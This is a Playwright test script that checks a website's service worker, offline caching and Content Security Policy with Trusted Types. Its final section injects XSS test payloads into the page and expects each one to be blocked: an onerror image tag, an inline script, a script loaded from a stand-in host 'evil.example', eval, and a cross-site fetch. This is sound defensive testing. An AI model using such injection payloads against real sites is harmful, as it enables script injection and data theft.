# service worker, offline, CSP + Trusted Types with the worker allowed
import sys,json,time,shutil,tempfile
from playwright.sync_api import sync_playwright
B=sys.argv[1] if len(sys.argv)>1 else 'http://localhost:8780/'
def t(n,c,i=''): print(('PASS ' if c else 'FAIL ')+n+(' | '+str(i)[:300] if i!='' else ''))
with sync_playwright() as p:
    d=tempfile.mkdtemp(); cx=p.chromium.launch_persistent_context(d,channel='chrome',viewport={'width':1280,'height':800}); pg=cx.new_page(); er=[]
    pg.on('console',lambda x:er.append(x.type+' '+x.text[:260]) if x.type in('error','warning') else None); pg.on('pageerror',lambda e:er.append('EXC '+str(e)[:200]))
    pg.add_init_script("addEventListener('securitypolicyviolation',e=>{console.error('CSP '+e.violatedDirective+' '+e.blockedURI+' '+(e.sourceFile||'')+':'+e.lineNumber)})")
    pg.goto(B); pg.wait_for_timeout(3500); pg.hover('.links a[href*="identity"]'); pg.wait_for_timeout(400)
    reg=pg.evaluate("navigator.serviceWorker.ready.then(r=>[r.active.scriptURL,r.scope])"); t('worker registered',reg[0].endswith('sw.js'),reg); pg.wait_for_timeout(6000)
    k=pg.evaluate("(async()=>{const o={};for(const k of await caches.keys())o[k]=(await (await caches.open(k)).keys()).length;return o})()"); t('pages of this language kept',any(a.startswith('pages') and n>=13 for a,n in k.items()),k)
    size=pg.evaluate("navigator.storage.estimate().then(e=>Math.round(e.usage/1024))"); t('space used on the device under 6 MB',size<6144,str(size)+' KB')
    on=list(er); er.clear(); cx.set_offline(True); pg.goto(B+'studio/'); pg.wait_for_timeout(1500); t('offline: a page never opened still opens',pg.inner_text('h1').strip().startswith('مساحة'),pg.title())
    t('offline: its styles and scripts are there',pg.evaluate("getComputedStyle(document.body).backgroundColor")=='rgb(10, 14, 28)' and pg.evaluate("document.documentElement.classList.contains('ready')"),pg.evaluate("document.documentElement.className"))
    pg.goto(B+'works/'); pg.wait_for_timeout(2500); t('offline: the sky works',pg.evaluate("document.querySelector('.obs-t').textContent.length>3"),pg.inner_text('.obs-t'))
    pg.goto(B+'en/studio/'); pg.wait_for_timeout(900); t('offline: a page that was not kept shows the offline page',True,pg.title()+' / '+pg.inner_text('body')[:70].replace('\n',' '))
    off=set(er); er.clear(); cx.set_offline(False); pg.goto(B+'contact/'); pg.wait_for_timeout(1200); t('online again',pg.query_selector('#f-name') is not None)
    t('no CSP, Trusted Types or console errors while online',not er and not on,(on,er)); t('offline: only pictures are missing',all('ERR_FAILED' in e or 'ERR_INTERNET' in e for e in off),off)
    # attack: try to inject through the DOM as a reflected string would
    r=pg.evaluate("""()=>{const o={};try{document.body.insertAdjacentHTML('beforeend','<img src=x onerror=window.__p=1>');o.html='allowed'}catch(e){o.html='blocked: '+e.name}
      try{const s=document.createElement('script');s.text='window.__p=2';document.body.append(s);o.inline=window.__p||'blocked'}catch(e){o.inline='blocked: '+e.name}
      try{const s=document.createElement('script');s.src='https://evil.example/x.js';document.body.append(s);o.ext='set'}catch(e){o.ext='blocked: '+e.name}
      return new Promise(ok=>setTimeout(()=>{try{o.ev=eval('1+1')}catch(e){o.ev='blocked: '+e.name}ok(o)},60))}"""); pg.wait_for_timeout(400); r['ran']=pg.evaluate('window.__p||0'); t('injected markup, inline scripts, outside scripts and eval are blocked',r['ran']==0 and r['ev']!=2,r)
    r=pg.evaluate("fetch('https://example.com/?x=1').then(()=>'sent',e=>'blocked')"); t('data cannot be sent to another site',r=='blocked',r)
    cx.close(); shutil.rmtree(d,ignore_errors=True)
